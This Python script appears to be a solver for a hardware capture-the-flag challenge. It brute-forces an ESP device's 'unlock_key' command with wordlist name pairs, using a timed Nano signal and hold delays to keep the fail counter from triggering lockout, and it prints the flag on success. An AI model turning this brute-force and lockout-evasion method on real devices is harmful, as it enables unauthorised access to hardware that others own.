#!/usr/bin/env python3
# python solver.py --esp /dev/ttyUSB0 --nano /dev/ttyUSB1


import serial, time, json, re, itertools, argparse

ap = argparse.ArgumentParser()
ap.add_argument("--esp", required=True)
ap.add_argument("--nano", required=True)
ap.add_argument("--wl", default="minions_wordlist.txt")
ap.add_argument("--pre", type=float, default=0.003)
ap.add_argument("--hold", type=float, default=0.13, help=">= sketch HOLD_MS (s)")
ap.add_argument("--rtimeout", type=float, default=0.35)
ap.add_argument("--period", type=float, default=8.0)
ap.add_argument("--guard-pre", type=float, default=1.0)
ap.add_argument("--guard-post", type=float, default=1.0)
ap.add_argument("--no-order", action="store_true")
ap.add_argument("--complement", action="store_true")
ap.add_argument(
    "--reverse",
    action="store_true",
    help="reverse wordlist order (sweep high-index pairs first)",
)
A = ap.parse_args()

BAUD = 115200
esp = serial.Serial(A.esp, BAUD, timeout=0.05)
nano = serial.Serial(A.nano, BAUD, timeout=0.05)
t_ref = time.time()


def js(resp):
    m = re.search(r"\{.*\}", resp, re.S)
    if not m:
        return {"raw": resp.strip()}
    try:
        return json.loads(m.group(0))
    except Exception:
        return {"raw": m.group(0)}


def read_json(timeout):
    buf, t0 = b"", time.time()
    while time.time() - t0 < timeout:
        c = esp.read(256)
        if c:
            buf += c
            if b"}" in buf and b"status" in buf:
                break
    return js(buf.decode("latin1", "replace"))


def anchor_to_boot():
    global t_ref
    print(">>> Press the EN / RESET button on the ESP now (waiting for boot banner)...")
    esp.reset_input_buffer()
    buf, t0 = b"", time.time()
    while time.time() - t0 < 30:
        c = esp.read(256)
        if c:
            buf += c
            if b"UART CLI active" in buf:
                t_ref = time.time()
                print("[i] anchored to boot banner.")
                return True
    t_ref = time.time()
    print("[!] no banner in 30s — phase guessed, faults likely. Press EN and rerun.")
    return False


def wait_safe():
    while True:
        ph = (time.time() - t_ref) % A.period
        if ph < A.guard_post or ph > A.period - A.guard_pre:
            time.sleep(0.02)
        else:
            return


def guess(n1, n2):
    wait_safe()
    esp.reset_input_buffer()
    nano.reset_input_buffer()
    tg = time.time()
    nano.write(b"G")
    nano.flush()
    time.sleep(A.pre)
    esp.write(f"unlock_key {n1}-{n2}\n".encode())
    esp.flush()
    r = read_json(A.rtimeout)
    dt = time.time() - tg
    if dt < A.hold:
        time.sleep(A.hold - dt)
    return r


def build_pairs(names):
    if A.complement:
        n = len(names)
        return [(names[i], names[j]) for i in range(n) for j in range(n) if i >= j]
    if A.no_order:
        return list(itertools.combinations(names, 2))
    return list(itertools.product(names, repeat=2))


def main():
    global t_ref
    names = [l.strip() for l in open(A.wl, encoding="utf-8") if l.strip()]
    if A.reverse:
        names = names[::-1]
    pairs = build_pairs(names)
    anchor_to_boot()
    restarts = 0
    while True:
        total = len(pairs)
        t0 = time.time()
        faulted = False
        print(
            f"[+] sweeping {total} pairs (guard {A.guard_pre}/{A.guard_post}s around {A.period}s)"
        )
        for i in range(total):
            n1, n2 = pairs[i]
            r = guess(n1, n2)
            st = r.get("status")
            if st == "unlocked":
                print(f"\n[*] {n1}-{n2}\n[*] FLAG: {r.get('flag')}")
                return
            if "bus_fault" in str(r):
                restarts += 1
                print(
                    f"\n[!] BUS FAULT at idx {i} ({n1}-{n2}) — re-anchoring to recovery, restart #{restarts}"
                )
                time.sleep(1.5)
                t_ref = time.time()
                faulted = True
                break
            if st in ("locked", "error"):
                esp.reset_input_buffer()
                esp.write(b"status\n")
                esp.flush()
                chk = read_json(0.4)
                if chk.get("fail_counter", 0) != 0 or chk.get("reason") != "ready":
                    print(f"\n[!] locked idx {i}: {chk} — raise HOLD_MS/--hold.")
                    return
            if i % 50 == 0:
                print(
                    f"  [{i}/{total}] {n1}-{n2:12} {st}  ({(i + 1) / max(time.time() - t0, 1e-9):.1f}/s)"
                )
        if not faulted:
            print("[-] exhausted, no unlock.")
            return
        if restarts > 6:
            print(
                "[!] too many faults — widen --guard-pre/--guard-post, or press EN and rerun."
            )
            return


if __name__ == "__main__":
    main()
